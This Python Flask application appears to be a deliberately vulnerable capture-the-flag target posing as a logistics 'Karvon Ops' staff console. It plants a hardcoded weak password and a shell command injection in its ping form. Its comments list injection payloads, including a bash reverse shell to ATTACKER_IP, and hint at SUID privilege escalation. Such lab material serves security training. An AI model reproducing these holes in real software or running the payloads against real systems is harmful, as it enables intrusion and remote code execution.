import subprocess
from flask import Flask, request, redirect, session, render_template_string

app = Flask(__name__)
app.secret_key = "karvon-ops-session-7c1f"

# VULN (weak/default credentials): a single staff account with a weak password.
# The password hash lives in the API database (api_db.staff_users as unsalted
# MD5); once cracked with rockyou it logs in here.
OPS_USER = "d.karimov"
OPS_PASS = "silkroad"

LOGIN = """
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Karvon Ops — sign in</title>
<style>
body{font-family:'Segoe UI',Arial,sans-serif;background:#0f1824;color:#d6e0ea;margin:0}
header{background:#182230;padding:16px 24px;font-weight:700}header span{color:#f5a623}
.box{max-width:380px;margin:70px auto;background:#182230;border:1px solid #243242;border-radius:12px;padding:32px}
h2{color:#fff}label{display:block;margin:14px 0 6px;font-weight:600}
input{width:100%;padding:11px;border:1px solid #2c3a4c;border-radius:6px;background:#0b1016;color:#e6eef7}
button{width:100%;margin-top:20px;padding:12px;border:none;border-radius:6px;background:#f5a623;color:#1a2330;font-weight:700;cursor:pointer}
.err{background:#3a1416;color:#ffb4b4;padding:10px;border-radius:6px;margin-top:14px;font-size:14px}
.muted{color:#7f909f;font-size:13px}
</style></head><body>
<header>KARVON<span>·</span>OPS <span class="muted" style="font-weight:400">— staff operations</span></header>
<div class="box">
  <h2>Operations sign-in</h2>
  <p class="muted">Authorized Karvon staff only.</p>
  <form method="post" action="/login">
    <label>Username</label><input name="username" autocomplete="off">
    <label>Password</label><input name="password" type="password" autocomplete="off">
    <button>Sign in</button>
  </form>
  {% if error %}<div class="err">{{ error }}</div>{% endif %}
</div></body></html>
"""

PANEL = """
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Karvon Ops — console</title>
<style>
body{font-family:'Segoe UI',Arial,sans-serif;background:#0f1824;color:#d6e0ea;margin:0}
header{background:#182230;padding:16px 24px;font-weight:700;display:flex;justify-content:space-between}
header span{color:#f5a623}a{color:#7fb2e6}
.wrap{max-width:760px;margin:34px auto;padding:0 24px}
.card{background:#182230;border:1px solid #243242;border-radius:10px;padding:24px;margin-bottom:20px}
h2{color:#fff;margin-top:0}
input{padding:11px;border:1px solid #2c3a4c;border-radius:6px;background:#0b1016;color:#e6eef7;width:65%}
button{padding:11px 18px;border:none;border-radius:6px;background:#1b63b0;color:#fff;font-weight:600;cursor:pointer}
pre{background:#0b1016;color:#9fe6b4;padding:16px;border-radius:8px;overflow:auto;font-size:13px;white-space:pre-wrap}
.muted{color:#7f909f;font-size:13px}
</style></head><body>
<header><div>KARVON<span>·</span>OPS CONSOLE</div><div><span class="muted">{{ user }}</span> · <a href="/logout">log out</a></div></header>
<div class="wrap">
  <div class="card">
    <h2>Warehouse connectivity check</h2>
    <p class="muted">Ping a warehouse node to confirm it's online. Enter a hostname or IP.</p>
    <form method="post" action="/ping">
      <input name="host" placeholder="10.20.0.5" value="">
      <button>Ping</button>
    </form>
    {% if output is not none %}<h3>Result</h3><pre>{{ output }}</pre>{% endif %}
  </div>
  <div class="card muted">
    Warehouse nodes: wh-tashkent (10.20.0.5), wh-almaty (10.20.0.9), wh-bishkek (10.20.0.14)
  </div>
</div></body></html>
"""


@app.route("/", methods=["GET", "POST"])
def index():
    # Not authenticated: show the login page directly (HTTP 200) so the service
    # is discoverable and the login form is the landing page.
    if not session.get("auth"):
        error = None
        if request.method == "POST":
            if request.form.get("username") == OPS_USER and request.form.get("password") == OPS_PASS:
                session["auth"] = True
                return redirect("/")
            error = "Invalid credentials."
        return render_template_string(LOGIN, error=error)
    return render_template_string(PANEL, user=OPS_USER, output=None)


@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("username") == OPS_USER and request.form.get("password") == OPS_PASS:
            session["auth"] = True
            return redirect("/")
        error = "Invalid credentials."
    return render_template_string(LOGIN, error=error)


@app.route("/logout")
def logout():
    session.clear()
    return redirect("/login")


@app.route("/ping", methods=["POST"])
def ping():
    if not session.get("auth"):
        return redirect("/login")
    host = request.form.get("host", "")
    # VULN (OS command injection -> RCE): host is passed straight to the shell
    # with no filtering, so any shell metacharacter injects a command. Runs as
    # the low-privilege user appuser. Examples:
    #   127.0.0.1; id
    #   127.0.0.1; cat /home/appuser/user.txt          (read the user flag)
    #   127.0.0.1; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1   (reverse shell)
    # Then escalate via the SUID find binary to read /root/root.txt.
    cmd = "ping -c 1 " + host
    try:
        # executable=/bin/bash so standard bash payloads (e.g. the >& reverse
        # shell) work directly, instead of defaulting to /bin/sh (dash).
        out = subprocess.run(cmd, shell=True, executable="/bin/bash",
                             capture_output=True, text=True)
        result = out.stdout + out.stderr
    except Exception as e:
        result = str(e)
    return render_template_string(PANEL, user=OPS_USER, output=result or "(no output)")


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
